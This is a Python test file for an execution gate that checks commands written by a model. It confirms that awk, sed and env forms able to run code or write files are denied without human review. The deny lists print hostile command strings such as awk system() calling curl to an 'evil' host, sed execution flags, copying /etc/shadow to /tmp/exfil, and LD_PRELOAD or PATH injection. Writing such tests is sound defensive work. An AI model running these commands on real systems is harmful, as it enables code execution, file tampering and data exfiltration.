"""P1-A regression: interpreter-in-disguise primitives must not be SAFE_READ/no-HITL.

Audit P0-3: awk/sed/env were classified SAFE_READ with no positional value
rules, giving model-generated program text a no-HITL path to arbitrary code
execution (awk system(), GNU sed s///e, env-wrapped interpreters) and file
writes (awk redirection, sed -i / w command).

Contract:
- executing/writing constructs -> GateDenied outright
- benign parsing uses remain allowed, SAFE_READ, require_hitl False
"""
import pytest

from app.core.exec_gate import ExecRequest, validate_exec_request, GateDenied, RiskClass


def _v(cmd: str):
    return validate_exec_request(ExecRequest.from_string(cmd, source="test"))


# ── awk: must DENY execution / write constructs ───────────────────────────────

@pytest.mark.parametrize("cmd", [
    "awk 'BEGIN{system(\"id > /tmp/pwned\")}' /etc/passwd",
    "awk '/x/{system(\"curl http://evil\")}' f.txt",
    "awk '{print > \"/tmp/owned\"}' /etc/passwd",
    "awk '{print >> \"/tmp/owned\"} END{}' f",
    "awk 'BEGIN{\"id\" | getline out; print out}'",
    "awk 'BEGIN{while ((\"ls\") |& getline) print}'",
    # program text from a file cannot be scanned inline — denied by policy
    "awk -f script.awk data.txt",
])
def test_awk_exec_and_write_constructs_denied(cmd):
    with pytest.raises(GateDenied):
        _v(cmd)


@pytest.mark.parametrize("cmd", [
    "awk '{print $1}' /etc/passwd",
    "awk -F ':' '/root/{print $NF}' /etc/passwd",
    "awk -v x=1 'BEGIN{print x}'",
])
def test_awk_benign_parsing_allowed(cmd):
    v = _v(cmd)
    assert v.risk == RiskClass.SAFE_READ
    assert not v.require_hitl


# ── sed: must DENY shell-execution and in-place/file-write forms ─────────────

@pytest.mark.parametrize("cmd", [
    "sed 's/.*/echo pwned/e' /etc/passwd",
    "sed 's/foo/bar/ge' file.txt",
    "sed -n 'e' file.txt",
    "sed -i 's/a/b/' /etc/passwd",
    "sed --in-place 's/a/b/' config",
    "sed 'w /tmp/exfil' /etc/shadow",
    "sed 's/x/y/w /tmp/out' file",
])
def test_sed_exec_and_write_forms_denied(cmd):
    with pytest.raises(GateDenied):
        _v(cmd)


@pytest.mark.parametrize("cmd", [
    "sed -n '1p' /etc/passwd",
    "sed 's/foo/bar/g' file.txt",
    "sed -n '/error/p' log.txt",
    "sed '1d' file.txt",
])
def test_sed_benign_editing_allowed(cmd):
    v = _v(cmd)
    assert v.risk == RiskClass.SAFE_READ
    assert not v.require_hitl


# ── env: must never wrap an interpreter ───────────────────────────────────────

@pytest.mark.parametrize("cmd", [
    "env python3 /tmp/x.py",
    "env bash -c id",
    "env FOO=bar python3 -c 'print(1)'",
    "env sh /tmp/script.sh",
    "env perl exploit.pl",
])
def test_env_wrapped_interpreter_denied(cmd):
    with pytest.raises(GateDenied):
        _v(cmd)


@pytest.mark.parametrize("cmd", [
    "env",
    "env FOO=bar ls -la",
    "env LC_ALL=C grep root /etc/passwd",
])
def test_env_benign_allowed(cmd):
    v = _v(cmd)
    assert v.risk == RiskClass.SAFE_READ
    assert not v.require_hitl


@pytest.mark.parametrize("cmd", [
    "env | sort",          # literal pipe token — shell intent
    "env PATH=/tmp/evil ls",   # PATH injection redirects execvp
    "env LD_PRELOAD=/tmp/x.so ls",
    "env BASH_ENV=/tmp/x bash",
    "env IFS=$'\\n' id",   # shell-operator char in value
])
def test_env_hostile_forms_denied(cmd):
    with pytest.raises(GateDenied):
        _v(cmd)


# ── the gate's own interpreter ban still holds (regression guard) ────────────

@pytest.mark.parametrize("tool", ["python3", "perl", "bash", "sh", "node"])
def test_direct_interpreter_ban_intact(tool):
    with pytest.raises(GateDenied):
        _v(f"{tool} -c 'print(1)'")
